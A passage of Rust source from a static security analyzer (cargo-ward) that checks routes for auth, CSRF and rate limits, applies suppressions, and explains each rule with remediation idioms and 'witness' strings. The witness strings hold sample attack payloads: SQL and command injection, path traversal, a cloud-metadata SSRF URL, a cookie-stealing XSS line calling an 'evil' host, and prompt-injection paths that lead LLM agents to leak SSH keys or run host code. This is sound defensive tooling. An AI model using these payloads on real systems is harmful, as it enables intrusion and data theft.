                    cwe: RuleId::MissingRouteAuth.cwe().into(),
                    severity: RuleId::MissingRouteAuth.severity(),
                    title: RuleId::MissingRouteAuth.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Mutating route `{} {}` dispatches to `{}` without a dominating auth extractor, router middleware layer or session check.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated HTTP `{} {}` reaches `{}` directly.",
                        route.method, route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::MissingRouteAuth).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "registered without auth middleware layer".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no dominating session/auth extractor or guard in CFG".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            }

            // Auth/OTP brute-force rate-limit check (`WARD-RATELIMIT-120`)
            if is_auth_bruteforce_route && !route.middleware_rate_limit {
                if let Some((verifies_pw, has_rl, r_span)) = handler_rate_info.get(short_handler) {
                    if *verifies_pw && !*has_rl {
                        findings.push(Finding {
                            rule: RuleId::MissingAuthRateLimit,
                            code: RuleId::MissingAuthRateLimit.code().into(),
                            cwe: RuleId::MissingAuthRateLimit.cwe().into(),
                            severity: RuleId::MissingAuthRateLimit.severity(),
                            title: RuleId::MissingAuthRateLimit.title().into(),
                            function: route.handler_symbol.clone(),
                            span: r_span.clone(),
                            detail: format!(
                                "Authentication/OTP route `{} {}` (`{}`) verifies credentials without a rate-limit or throttle guard.",
                                route.method, route.path, route.handler_symbol
                            ),
                            witness: format!(
                                "Unthrottled credential/OTP brute-force against `{} {}`.",
                                route.method, route.path
                            ),
                            remediation: remediation_for(RuleId::MissingAuthRateLimit).into(),
                            trace: vec![TraceStep {
                                kind: "route".into(),
                                symbol: format!("{} {}", route.method, route.path),
                                detail: "auth route without rate limiter".into(),
                                span: route.span.clone(),
                            }],
                        });
                    }
                }
            }

            // Cookie-authenticated mutating routes require CSRF / Origin verification (`WARD-CSRF-091`)
            if is_mutating
                && !is_public_intentional
                && !is_mcp_route
                && !is_webhook_route
                && !route.middleware_csrf
            {
                if let Some((uses_cookie, has_csrf, c_span)) = handler_csrf_info.get(short_handler) {
                    if *uses_cookie && !*has_csrf {
                        findings.push(Finding {
                            rule: RuleId::MissingCsrfOnCookieMutation,
                            code: RuleId::MissingCsrfOnCookieMutation.code().into(),
                            cwe: RuleId::MissingCsrfOnCookieMutation.cwe().into(),
                            severity: RuleId::MissingCsrfOnCookieMutation.severity(),
                            title: RuleId::MissingCsrfOnCookieMutation.title().into(),
                            function: route.handler_symbol.clone(),
                            span: c_span.clone(),
                            detail: format!(
                                "Cookie-authenticated mutating route `{} {}` (`{}`) lacks a CSRF token or Origin/Sec-Fetch-Site verification guard.",
                                route.method, route.path, route.handler_symbol
                            ),
                            witness: format!(
                                "Cross-site form/fetch triggers `{} {}` carrying the victim's session cookie.",
                                route.method, route.path
                            ),
                            remediation: remediation_for(RuleId::MissingCsrfOnCookieMutation).into(),
                            trace: vec![
                                TraceStep {
                                    kind: "route".into(),
                                    symbol: format!("{} {}", route.method, route.path),
                                    detail: "cookie-authenticated mutating route".into(),
                                    span: route.span.clone(),
                                },
                                TraceStep {
                                    kind: "handler".into(),
                                    symbol: route.handler_symbol.clone(),
                                    detail: "no CSRF token or Origin check in handler CFG".into(),
                                    span: c_span.clone(),
                                },
                            ],
                        });
                    }
                }
            }
        } else {
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: if is_public_intentional {
                    "PUBLIC_INTENTIONAL".into()
                } else {
                    "UNVERIFIED".into()
                },
                basis: "handler symbol outside parsed crate scope or closure".into(),
                span: route.span.clone(),
            });
        }
    }

    // Deduplicate identical findings at the exact same (rule, file, line)
    let mut seen_key: FxHashSet<(String, String, usize)> = fx_set_with_capacity(findings.len());
    findings.retain(|f| {
        let key = (f.code.clone(), f.span.file.display().to_string(), f.span.line);
        seen_key.insert(key)
    });

    // Apply `ward.toml` global ignore_rules and inline `// ward:allow WARD-XXX-NNN` suppressions
    let config_ignored: HashSet<String> = config
        .ignore_rules
        .iter()
        .map(|r| r.to_ascii_uppercase())
        .collect();
    let before_suppression = findings.len();
    findings.retain(|f| {
        let code_up = f.code.to_ascii_uppercase();
        let cwe_up = f.cwe.to_ascii_uppercase();
        if config_ignored.contains(&code_up) || config_ignored.contains(&cwe_up) {
            return false;
        }
        if let Some(file_sup) = program.inline_suppressions.get(&f.span.file) {
            if let Some(line_sup) = file_sup.get(&f.span.line) {
                if line_sup.contains("ALL")
                    || line_sup.contains(&code_up)
                    || line_sup.contains(&cwe_up)
                {
                    return false;
                }
            }
        }
        true
    });
    let suppressed_count = before_suppression.saturating_sub(findings.len());

    // Sort findings by severity desc, then file/line
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.span.file.cmp(&b.span.file))
            .then_with(|| a.span.line.cmp(&b.span.line))
    });

    VerificationReport {
        tool: "cargo-ward".into(),
        version: env!("CARGO_PKG_VERSION").into(),
        files_parsed: program.files_parsed,
        functions_analyzed,
        routes_analyzed: route_audits.len(),
        sinks_checked,
        elapsed_ms,
        findings,
        suppressed_count,
        proofs,
        route_audits,
        parse_errors: program.parse_errors.clone(),
    }
}

/// Returns the official MITRE CWE documentation URI for a CWE identifier (e.g. `CWE-89`).
pub fn cwe_help_uri(cwe: &str) -> String {
    let digits = cwe
        .trim()
        .strip_prefix("CWE-")
        .or_else(|| cwe.trim().strip_prefix("cwe-"))
        .unwrap_or(cwe.trim())
        .trim_start_matches('0');
    if !digits.is_empty() && digits.chars().all(|c| c.is_ascii_digit()) {
        format!("https://cwe.mitre.org/data/definitions/{digits}.html")
    } else {
        "https://github.com/klarionsh/cargo-ward".into()
    }
}

/// Normalizes a `--explain` query (`CWE-89`, `cwe-089`, `89`, `WARD-SQLI-001`) and returns
/// all matching `RuleId`s in canonical order.
pub fn rules_matching_explain_query(query: &str) -> Vec<RuleId> {
    let trimmed = query.trim().to_ascii_uppercase();
    if trimmed.is_empty() {
        return Vec::new();
    }
    if let Some(exact) = RuleId::ALL.iter().copied().find(|r| r.code() == trimmed) {
        return vec![exact];
    }
    let normalized_cwe = if let Some(rest) = trimmed.strip_prefix("CWE-") {
        let num = rest.trim_start_matches('0');
        if num.is_empty() || !num.chars().all(|c| c.is_ascii_digit()) {
            return Vec::new();
        }
        format!("CWE-{num}")
    } else if trimmed.chars().all(|c| c.is_ascii_digit()) {
        let num = trimmed.trim_start_matches('0');
        if num.is_empty() {
            return Vec::new();
        }
        format!("CWE-{num}")
    } else {
        trimmed
    };

    RuleId::ALL
        .iter()
        .copied()
        .filter(|r| r.cwe() == normalized_cwe)
        .collect()
}

/// Returns GitHub Code Scanning SARIF `precision` classification (`"very-high"` or `"high"`).
pub fn rule_precision(rule: RuleId) -> &'static str {
    if !rule.required_taint().is_empty() {
        "very-high"
    } else {
        match rule {
            RuleId::TimingSideChannel
            | RuleId::CleartextSecretLogging
            | RuleId::HardcodedSecret
            | RuleId::HardcodedDbUriPassword
            | RuleId::DisabledTlsVerification
            | RuleId::JwtSignatureBypass
            | RuleId::JwtExpirationDisabled
            | RuleId::WeakCryptoHash
            | RuleId::BrokenCipherMode
            | RuleId::CStringUseAfterFree
            | RuleId::MutableStaticGlobalUb
            | RuleId::UninitializedMemoryUb
            | RuleId::MissingRouteAuth
            | RuleId::MissingCsrfOnCookieMutation
            | RuleId::UnauthenticatedMcpEndpoint
            | RuleId::UnverifiedWebhookHandler => "very-high",
            _ => "high",
        }
    }
}

/// Returns CVSS-aligned SARIF `security-severity` string for GitHub Code Scanning triage.
pub fn security_severity_score(severity: Severity) -> &'static str {
    match severity {
        Severity::Critical => "9.1",
        Severity::High => "7.5",
        Severity::Medium => "5.3",
    }
}

/// Describes the exploit attack surface and taint/proof mechanism for `--explain`.
pub fn attack_surface_summary(rule: RuleId) -> &'static str {
    let taint = rule.required_taint();
    if taint.intersects(TaintMask::SQLI) {
        "Untrusted HTTP, CLI or interprocedural input reaches a dynamic SQL query or identifier without parameterized binding or static allowlist validation."
    } else if taint.intersects(TaintMask::PATH.union(TaintMask::ZIP)) {
        "Untrusted path segments or archive member names reach filesystem path joins, extraction or file I/O without canonical containment verification."
    } else if taint.intersects(TaintMask::CMD) {
        "Untrusted input flows into OS process execution or CLI argument position without strict allowlist or option terminator protection."
    } else if taint.intersects(TaintMask::SSRF.union(TaintMask::WS_URL).union(TaintMask::DNS)) {
        "Untrusted URL or hostname reaches outbound HTTP, WebSocket or DNS client without public-IP egress validation (exposing cloud metadata and internal services)."
    } else if taint.intersects(TaintMask::REDIRECT) {
        "Untrusted target URL reaches HTTP redirect response without single-slash relative-path validation."
    } else if taint.intersects(TaintMask::XSS.union(TaintMask::SVG)) {
        "Untrusted or model-generated markup flows into HTML/SVG response rendering without escaping or HTML sanitization."
    } else if taint.intersects(TaintMask::UNSAFE_MEM) {
        "Untrusted index, length, pointer or byte slice enters an `unsafe` operation without a dominating bounds, alignment or validity proof."
    } else if taint.intersects(TaintMask::PANIC.union(TaintMask::ALLOC).union(TaintMask::SLEEP)) {
        "Remote request payload drives an unchecked slice, divisor, allocation capacity or sleep duration, enabling single-request crash or memory exhaustion DoS."
    } else if taint.intersects(TaintMask::PROMPT.union(TaintMask::MCP_TOOL).union(TaintMask::LLM_OUT).union(TaintMask::RAG)) {
        "Prompt-injected user, RAG or tool content crosses into system instructions, host execution, filesystem or browser rendering sinks."
    } else {
        match rule.domain() {
            "Auth & Session" => "HTTP, gRPC, WebSocket or MCP endpoint lacks a dominating authentication, CSRF, signature or rate-limit guard across all CFG paths.",
            "Crypto & TLS" => "Cryptographic primitive, key lifecycle, TLS verification or secret comparison violates constant-time or modern security invariants.",
            "Unsafe & FFI" => "Memory-safety or FFI boundary violates Rust aliasing, lifetime, alignment, initialization or unwind invariants.",
            "Async & DoS" => "Async runtime concurrency, lock discipline or unbounded resource consumption allows worker starvation, deadlocks or OOM.",
            "Secrets & PII" => "Sensitive credentials, tokens or regulated PII are hardcoded in source or exposed through logs, debug formatting or query strings.",
            "Cloud & Infra" => "Container, cloud IAM, metadata or transport policy exposes privileged infrastructure or unencrypted traffic.",
            "Supply Chain" => "Build script, proc-macro or Cargo dependency configuration permits unverified code execution or secret exfiltration during builds.",
            "AI & MCP" => "Prompt-injected user, RAG or tool content crosses into MCP tool dispatch, system prompts, host execution or browser rendering.",
            "Web & Network" => "Web transport, CORS, framing, proxy, redirect or GraphQL configuration exposes clients or internal networks.",
            "FS & Deser" => "Filesystem permissions, temporary files, symlinks or untrusted archive/deserialization handling exposes host files or memory.",
            _ => "Application configuration or dataflow violates security boundary invariants verified by cargo-ward's CFG and AST prover.",
        }
    }
}

/// Returns a copy-pasteable safe Rust remediation idiom for `--explain`.
pub fn safe_rust_idiom(rule: RuleId) -> &'static str {
    let taint = rule.required_taint();
    if taint.intersects(TaintMask::SQLI) {
        "let row = sqlx::query(\"SELECT id, email FROM users WHERE email = $1\")\n    .bind(&q.email)\n    .fetch_one(&pool)\n    .await?;\n// For dynamic identifiers (table/column/ORDER BY), use a static match allowlist:\nlet col = match q.sort.as_str() { \"name\" => \"name\", \"created\" => \"created_at\", _ => return Err(StatusCode::BAD_REQUEST) };"
    } else if taint.intersects(TaintMask::PATH.union(TaintMask::ZIP)) {
        "let base = std::fs::canonicalize(\"/var/uploads\")?;\nlet candidate = base.join(&q.file);\nlet resolved = std::fs::canonicalize(&candidate)?;\nif !resolved.starts_with(&base) {\n    return Err(StatusCode::FORBIDDEN);\n}\nlet bytes = std::fs::read(&resolved)?;"
    } else if taint.intersects(TaintMask::CMD) {
        "if !matches!(q.action.as_str(), \"status\" | \"version\") {\n    return Err(StatusCode::BAD_REQUEST);\n}\nCommand::new(\"/usr/bin/mytool\").arg(\"--\").arg(&q.action).status()?;"
    } else if taint.intersects(TaintMask::SSRF.union(TaintMask::WS_URL).union(TaintMask::DNS)) {
        "if !matches!(host.as_str(), \"api.example.com\" | \"cdn.example.com\") {\n    return Err(StatusCode::BAD_REQUEST);\n}\n// Or validate parsed URL scheme + resolved IPv4/IPv6 global routability before dialing."
    } else if taint.intersects(TaintMask::REDIRECT) {
        "if !next.starts_with('/') || next.starts_with(\"//\") || next.contains('\\\\') {\n    return Err(StatusCode::BAD_REQUEST);\n}\nRedirect::to(&next)"
    } else if taint.intersects(TaintMask::XSS.union(TaintMask::SVG)) {
        "let safe_html = ammonia::clean(&untrusted_html);\n// Or escape text nodes:\nlet safe_text = html_escape::encode_text(&q.term);"
    } else if rule == RuleId::TimingSideChannel {
        "use subtle::ConstantTimeEq;\nlet valid = bool::from(provided_sig.as_bytes().ct_eq(expected_sig.as_bytes()));\nif !valid { return Err(StatusCode::UNAUTHORIZED); }"
    } else if rule == RuleId::FfiUncaughtPanicUb {
        "// Safe under both `panic = \"abort\"` and `panic = \"unwind\"`:\n#[no_mangle]\npub extern \"C\" fn parse_len(ptr: *const u8, len: usize, out: *mut usize) -> i32 {\n    if ptr.is_null() || out.is_null() {\n        return -1;\n    }\n    let bytes = unsafe { std::slice::from_raw_parts(ptr, len) };\n    match std::str::from_utf8(bytes) {\n        Ok(s) => { unsafe { *out = s.len(); } 0 }\n        Err(_) => -2,\n    }\n}\n// Under `panic = \"unwind\"` only (`catch_unwind` is a no-op when `Cargo.toml` sets `panic = \"abort\"`):\n// std::panic::catch_unwind(|| ...).unwrap_or(-1)"
    } else if taint.intersects(TaintMask::UNSAFE_MEM) {
        "if idx < buf.len() {\n    // Dominated bounds proof or prefer safe `.get(idx)`:\n    let val = buf.get(idx).ok_or(StatusCode::BAD_REQUEST)?;\n}"
    } else if taint.intersects(TaintMask::ALLOC.union(TaintMask::SLEEP).union(TaintMask::TOKENS)) {
        "const MAX_ITEMS: usize = 4096;\nlet cap = q.count.min(MAX_ITEMS);\nlet buf: Vec<u8> = Vec::with_capacity(cap);"
    } else if rule.domain() == "Auth & Session" {
        "async fn admin_action(auth: AuthSession, Json(body): Json<Req>) -> Result<StatusCode, StatusCode> {\n    // Or enforce at router level: `.route_layer(axum::middleware::from_fn(require_auth))`\n    Ok(StatusCode::OK)\n}"
    } else {
        remediation_for(rule)
    }
}

/// Returns dominating proof-guard hints telling developers exactly what earns a `PROVED SAFE` certificate.
pub fn proof_guard_hints(rule: RuleId) -> Vec<&'static str> {
    let taint = rule.required_taint();
    let mut hints: Vec<&'static str> = Vec::new();
    if taint.intersects(TaintMask::SQLI) {
        hints.push("Parameterized queries (`sqlx::query(\"...\").bind(val)`) emit a static PROVED SAFE certificate.");
        hints.push("Dominating `matches!(ident, \"a\" | \"b\")`, `.parse::<u64>()`, `Uuid::parse_str()` or anchored `Regex::is_match` (`^[a-z0-9_]+$`) clears SQLI taint.");
    } else if taint.intersects(TaintMask::PATH.union(TaintMask::ZIP)) {
        hints.push("`std::fs::canonicalize(&candidate)?` followed by dominating `if !resolved.starts_with(&base) { return Err(...); }` proves containment.");
        hints.push("`Path::new(&p).file_name()`, `Path::components().all(|c| matches!(c, Component::Normal(_)))`, `ZipFile::enclosed_name()` or `!p.contains(\"..\") && !p.contains('/') && !p.is_absolute()` clears PATH/ZIP taint.");
        hints.push("Returning a validated path from a dedicated helper (`fn sanitize_path(...) -> Result<PathBuf>`) propagates the proved-safe lattice state to all callers.");
    } else if taint.intersects(TaintMask::SSRF.union(TaintMask::WS_URL).union(TaintMask::DNS)) {
        hints.push("Dominating `matches!(host, \"a.com\" | \"b.com\")`, anchored `Regex::is_match` or a checked `validate_url(&u)?` helper clears SSRF taint.");
    } else if taint.intersects(TaintMask::CMD) {
        hints.push("Dominating `matches!(arg, \"opt1\" | \"opt2\")`, anchored `Regex::is_match` (`^[a-zA-Z0-9_-]+$`), `.parse::<u64>()` or `!arg.starts_with('-')` clears CMD taint.");
    } else if taint.intersects(TaintMask::REDIRECT) {
        hints.push("Dominating `if !dest.starts_with('/') { return Err(...); }`, `safe_return_to(&dest)` or fixed-prefix `format!(\"/path?next={}\", ...)` clears REDIRECT taint.");
    } else if taint.intersects(TaintMask::XSS.union(TaintMask::SVG)) {
        hints.push("`html_escape::encode_text`, `ammonia::clean` or anchored `Regex::is_match` clears XSS/SVG taint.");
    } else if rule == RuleId::TimingSideChannel {
        hints.push("`subtle::ConstantTimeEq::ct_eq`, `ring::constant_time::verify_slices_are_equal` or `hmac::Mac::verify_slice` emits a PROVED SAFE timing certificate.");
    } else if rule == RuleId::FfiUncaughtPanicUb {
        hints.push("Replace `.unwrap()`, `.expect()` and `panic!()` inside `extern \"C\"` with `match` or `if let` returning a C error code or null pointer (safe under both `panic = \"abort\"` and `panic = \"unwind\"`).");
        hints.push("When `Cargo.toml` uses `panic = \"unwind\"` (the default), wrapping the `extern \"C\"` body in `std::panic::catch_unwind(|| ...)` catches panics before the FFI boundary.");
        hints.push("When `Cargo.toml` sets `panic = \"abort\"` in `[profile.*]`, `std::panic::catch_unwind` is a no-op and does not suppress `WARD-FFIPANIC-039`.");
    } else if taint.intersects(TaintMask::ALLOC.union(TaintMask::SLEEP).union(TaintMask::TOKENS)) {
        hints.push("`.min(MAX_BOUND)`, `.clamp(0, MAX_BOUND)` or dominating `if n > MAX_BOUND { return Err(...); }` clears ALLOC/SLEEP/TOKENS taint.");
    } else if taint.intersects(TaintMask::PANIC.union(TaintMask::UNSAFE_MEM)) {
        hints.push("Dominating `if idx >= buf.len() { return Err(...); }`, `if ptr.is_null() { return ...; }`, `is_char_boundary` or `if d == 0 { return Err(...); }` proves safety.");
    } else if rule.domain() == "Auth & Session" {
        hints.push("Typed auth extractors (`AuthSession`, `AdminUser`), router `.route_layer(from_fn(require_auth))` or dominating `let Some(s) = resolve_session(&headers).await else { return Err(...); };` prove route dominance.");
    } else {
        hints.push("Fix the underlying configuration or add a custom sanitizer in `ward.toml` (`[[custom_sanitizers]]`).");
    }
    hints.push("For verified intentional exceptions, annotate with `// ward:allow <RULE-CODE> -- <reason>` or configure `ignore_rules` in `ward.toml`.");
    hints
}

pub fn concrete_witness(rule: RuleId, var: &str, sink: &str) -> String {
    match rule {
        RuleId::SqlInjection => {
            format!("{var} = \"' OR 1=1 --\" reaches dynamic SQL sink `{sink}` without parameterized `.bind()`")
        }
        RuleId::PathTraversal => {
            format!("{var} = \"/etc/passwd\" (or \"../../etc/passwd\") overwrites base path in `{sink}` without canonicalize()+starts_with() guard")
        }
        RuleId::CommandInjection => {
            format!("{var} = \"; id #\" reaches OS command sink `{sink}` without allowlist validation")
        }
        RuleId::Ssrf => {
            format!("{var} = \"http://169.254.169.254/latest/meta-data/\" reaches outbound request `{sink}` without public-IP egress validation")
        }
        RuleId::OpenRedirect => {
            format!("{var} = \"https://evil.example\" (or \"//evil.example\") reaches `{sink}` without relative-path guard")
        }
        RuleId::TimingSideChannel => {
            format!("Non-constant-time `==`/`!=` on `{var}` leaks secret bytes via response timing")
        }
        RuleId::RemotePanicDos => {
            format!("{var} = \"\\u{{1F600}}\" (multi-byte UTF-8) or empty/malformed payload triggers runtime panic at `{sink}`")
        }
        RuleId::UnsafeTaintedReach => {
            format!("Attacker-controlled `{var}` reaches `unsafe` sink `{sink}` without a dominating bounds check")
        }
        RuleId::MissingRouteAuth => format!("Unauthenticated request reaches `{sink}`"),
        RuleId::HardcodedSecret => {
            format!("Static credential literal `{var}` committed to source code")
        }
        RuleId::PermissiveCors => {
            "Cross-origin attacker page can issue credentialed browser requests and read responses".into()
        }
        RuleId::UnboundedDeserialization => {
            format!("16-byte crafted payload with huge length prefix in `{var}` triggers OOM panic in `{sink}`")
        }
        RuleId::DisabledTlsVerification => {
            "Active network MitM with self-signed certificate intercepts outbound TLS traffic silently".into()
        }
        RuleId::JwtSignatureBypass => {
            "Attacker-forged JWT claims (`{\"role\":\"admin\"}`) accepted without verifying cryptographic signature".into()
        }
        RuleId::HtmlXss => {
            format!("{var} = \"<script>fetch('//evil/?c='+document.cookie)</script>\" renders unescaped HTML in `{sink}`")
        }
        RuleId::WeakCryptoHash => {
            format!("Collision / preimage / rainbow-table attack breaks weak primitive `{sink}`")
        }
        RuleId::InsecurePrng => {
            format!("Predictable PRNG state in `{sink}` allows offline prediction of future tokens/secrets")
        }
        RuleId::ZipSlipTraversal => {
            format!("Archive member `../../etc/cron.d/pwn` escapes extraction root in `{sink}`")
        }
        RuleId::InsecureCookieFlags => {
            "Session cookie readable by JavaScript (`http_only(false)`) or transmitted over plaintext HTTP (`secure(false)`)".into()
        }
        RuleId::DynamicRegexDos => {
            format!("Attacker-supplied regex `{var}` triggers exponential backtracking or excessive DFA compilation memory in `{sink}`")
        }
        RuleId::CleartextSecretLogging => {
            format!("Cleartext secret `{var}` persisted to centralized logs / stdout via `{sink}`")
        }
        RuleId::HttpHeaderInjection => {
            format!("{var} = \"a\\\"; Domain=.evil.com\" or CRLF injects arbitrary HTTP header directives into `{sink}`")
        }
        RuleId::NoSqlInjection => {
            format!("{var} = \"{{\\\"$ne\\\": null}}\" or attacker command manipulates `{sink}`")
        }
        RuleId::TemplateInjection => {
            format!("{var} = \"{{{{ self }}}}\" executes arbitrary template expressions in `{sink}`")
        }
        RuleId::CodeScriptInjection => {
            format!("Attacker-controlled `{var}` executes arbitrary code/script inside `{sink}`")
        }
        RuleId::LdapInjection => {
            format!("{var} = \"*)(uid=*))(|(uid=*\" alters LDAP filter logic in `{sink}`")
        }
        RuleId::EmailHeaderInjection => {
            format!("{var} = \"Hi\\r\\nBcc: victim@corp\" injects arbitrary SMTP headers in `{sink}`")
        }
        RuleId::JwtExpirationDisabled => {
            "Expired or indefinitely replayed JWT remains accepted forever (`validate_exp = false`)".into()
        }
        RuleId::DebugAuthBypass => {
            "Setting bypass environment variable or debug build disables authentication globally".into()
        }
        RuleId::BrokenCipherMode => {
            format!("Cipher `{sink}` leaks plaintext structure (ECB) or succumbs to key/padding oracle attacks")
        }
        RuleId::StaticIvOrNonce => {
            "Static IV/nonce reuse across messages reveals plaintext XOR and breaks AEAD authentication key".into()
        }
        RuleId::WeakAsymmetricKeySize => {
            "Short RSA modulus (< 2048 bits) can be factored offline to recover private keys".into()
        }
        RuleId::WeakPasswordKdf => {
            "GPU cracking recovers passwords orders of magnitude faster without Argon2id/high-cost KDF".into()
        }
        RuleId::HardcodedCryptoKey => {
            "Anyone with binary or repo access can forge tokens or decrypt all application data".into()
        }
        RuleId::CleartextSecretTransmission => {
            "Credentials sent over unencrypted `http://` can be sniffed on any intermediate network hop".into()
        }
        RuleId::WeakTlsProtocolVersion => {
            "Active network attacker downgrades TLS handshake to broken TLS 1.0/1.1 ciphers".into()
        }
        RuleId::UninitializedMemoryUb => {
            "Reading uninitialized bytes triggers instant Rust undefined behavior and leaks heap secrets".into()
        }
        RuleId::CStringUseAfterFree => {
            "Temporary `CString` drops at semicolon while raw `*const c_char` pointer dangles into freed memory".into()
        }
        RuleId::FfiUncaughtPanicUb => {
            "Unwinding across plain `extern \"C\"` forces an immediate process abort on Rust 1.81+ (and undefined behavior on pre-1.81 toolchains); under `panic = \"abort\"`, `catch_unwind` is a no-op and still aborts the host process".into()
        }
        RuleId::MutableStaticGlobalUb => {
            "Concurrent access to `static mut` creates aliased mutable references (UB) and data races".into()
        }
        RuleId::UncheckedZeroCopyDeser => {
            format!("Crafted bytes in `{var}` corrupt pointers/enums via unchecked zero-copy cast in `{sink}`")
        }
        RuleId::DecompressionBomb => {
            "Kilobyte gzip/zstd/brotli bomb expands to gigabytes via unbounded `read_to_end`, crashing the process".into()
        }
        RuleId::InsecureTempFile => {
            "Predictable `/tmp/` filename enables symlink attack or cross-user file clobbering".into()
        }
        RuleId::WorldWritablePermissions => {
            "Any local user or compromised sidecar can read/overwrite `0o777`/`0o666` file".into()
        }
        RuleId::DisabledBodyLimit => {
            "Single unauthenticated multi-gigabyte POST body exhausts server RAM immediately".into()
        }
        RuleId::UnboundedAllocation => {
            format!("{var} = 10_000_000_000 triggers immediate OOM abort inside `{sink}`")
        }
        RuleId::HandlerMemoryLeak => {
            "Repeated HTTP requests permanently leak heap memory until OOM kill".into()
        }
        RuleId::BlockingCallInAsync => {
            "Concurrent requests block all Tokio worker threads, stalling every other connection".into()
        }
        RuleId::StdMutexAcrossAwait => {
            "Holding `std::sync::MutexGuard` across `.await` deadlocks the async executor".into()
        }
        RuleId::DebugDeriveOnSecretStruct => {
            "Formatting struct with `{:?}` prints cleartext secret fields into logs and error traces".into()
        }
        RuleId::HardcodedDbUriPassword => {
            "Embedded database/broker password in source URI grants direct datastore access".into()
        }
        RuleId::ErrorDebugLeakInResponse => {
            "Internal SQL queries, table names or file paths exposed to remote callers via `{:?}`".into()
        }
        RuleId::McpToolCommandInjection => {
            format!("Prompt-injected MCP tool argument `{var}` reaches dangerous sink `{sink}`")
        }
        RuleId::SystemPromptInjection => {
            format!("Attacker-controlled `{var}` overrides LLM instructions inside `{sink}`")
        }
        RuleId::BuildScriptSupplyChain => {
            "Build script executes remote download or outbound network call at `cargo build` time".into()
        }
        RuleId::ExpressionInjection => {
            format!("Attacker expression `{var}` reaches dynamic evaluator `{sink}`")
        }
        RuleId::CsvFormulaInjection => {
            format!("{var} = \"=HYPERLINK(\\\"https://evil\\\")\" executes spreadsheet formula via `{sink}`")
        }
        RuleId::XmlXxe => {
            format!("External entity `<!ENTITY xxe SYSTEM \"file:///etc/passwd\">` parsed in `{sink}`")
        }
        RuleId::UnrestrictedFileUpload => {
            format!("Client multipart filename `{var}` controls upload destination path or extension")
        }
        RuleId::CommandArgumentInjection => {
            format!("{var} = \"--upload-pack=sh -c id\" injects arbitrary CLI option into `{sink}`")
        }
        RuleId::HostHeaderInjection => {
            "Forged `Host: evil.example` header poisons generated password-reset or OAuth callback link".into()
        }
        RuleId::WebSocketOriginMissing => {
            "Cross-site attacker page opens authenticated WebSocket session via browser cookies (CSWSH)".into()
        }
        RuleId::HttpClientNoTimeout => {
            "Slowloris upstream holds socket open forever, exhausting worker pool without client timeout".into()
        }
        RuleId::FilesystemToctou => {
            "Local attacker swaps target file with symlink between `exists()` check and `write`/`open`".into()
        }
        RuleId::UnsafeNullPtrDeref => {
            format!("Null pointer `{var}` dereferenced in `unsafe` without dominating `.is_null()` check")
        }
        RuleId::UnsafeSendSyncImpl => {
            "Manual `unsafe impl Send`/`Sync` can introduce data races if inner pointers lack synchronization".into()
        }
        RuleId::UntrustedDivideByZero => {
            format!("{var} = 0 triggers runtime integer divide-by-zero panic in handler")
        }
        RuleId::HandlerLockPoisoning => {
            "Single panic while holding `std::sync::Mutex` poisons lock and panics every future request".into()
        }
        RuleId::SecretInQueryParam => {
            format!("Sensitive query parameter `{var}` is recorded in reverse-proxy, CDN and browser history logs")
        }
        RuleId::UnpinnedCargoDependency => {
            "Unpinned git branch or `*` dependency silently pulls tampered upstream commits on build".into()
        }
        RuleId::UnauthenticatedMcpEndpoint => {
            "Unauthenticated caller invokes MCP tools/resources over HTTP/SSE without bearer or OAuth verification".into()
        }
        RuleId::UnsandboxedLlmCodeExec => {
            format!("Prompt-injected model output `{var}` executes arbitrary host code inside `{sink}`")
        }
        RuleId::UnboundedAgentLoop => {
            "Adversarial prompt traps autonomous agent in infinite LLM/tool loop, exhausting tokens and CPU".into()
        }
        RuleId::LlmToolSecretLeak => {
            "Host environment variables or API keys returned to LLM context can be exfiltrated via prompt injection".into()
        }
        RuleId::UnsanitizedLlmHtmlRender => {
            format!("Prompt-injected `<script>` / `<img onerror=...>` in `{var}` executes in user browser via `{sink}`")
        }
        RuleId::UntrustedModelArtifactLoad => {
            format!("Attacker-controlled model path `{var}` loads tampered weights or pickle payload in `{sink}`")
        }
        RuleId::McpWorkspaceEscape => {
            format!("MCP tool argument `{var} = \"../../.ssh/id_rsa\"` escapes workspace root at `{sink}`")
        }
        RuleId::AgentFetcherSsrf => {
            format!("Indirect prompt injection directs `{var} = \"http://169.254.169.254/latest/meta-data/\"` into `{sink}`")
        }
        RuleId::UnsafeDoubleFree => {
            "Freeing the same raw pointer twice corrupts the allocator freelist and triggers RCE / abort (UB)".into()
        }
        RuleId::UnsafeTransmuteUb => {
            "Invalid `mem::transmute` violates Rust aliasing or type-validity invariants (instant UB)".into()
        }
        RuleId::FfiMissingNullTerminator => {
            "C callee reads past end of non-NUL-terminated Rust `&str` buffer into adjacent heap secrets".into()
        }
        RuleId::IncorrectSizeOfReference => {
            "`size_of::<&T>()` returns 8 bytes (pointer width) instead of pointee size, truncating or corrupting memory".into()
        }
        RuleId::UnsafeOutOfBoundsWrite => {
            format!("Untrusted `{var}` drives out-of-bounds memory write inside `{sink}` without bounds proof")
        }
        RuleId::UnsafeOutOfBoundsRead => {
            format!("Untrusted `{var}` drives out-of-bounds memory read inside `{sink}` without bounds proof")
        }
        RuleId::UntrustedIntegerOverflowAlloc => {
            format!("Crafted `{var}` wraps allocation size multiplication to small buffer, leading to OOB write/OOM")
        }
        RuleId::UnsafeNumericTruncation => {
            format!("Large 64-bit `{var}` silently truncates via narrowing `as` cast before `{sink}`")
        }
        RuleId::UncheckedUtf8FromUntrusted => {
            format!("Invalid UTF-8 byte sequence `[0xff, 0xfe]` in `{var}` triggers instant Rust UB in `{sink}`")
        }
        RuleId::MaybeUninitWithoutWrite => {
            "Calling `.assume_init()` on freshly created `MaybeUninit::uninit()` triggers immediate UB".into()
        }
        RuleId::UnverifiedWebhookHandler => {
            "Forged POST payload from any internet IP triggers billing, provisioning or state-change webhook".into()
        }
        RuleId::HeaderIpAuthSpoofing => {
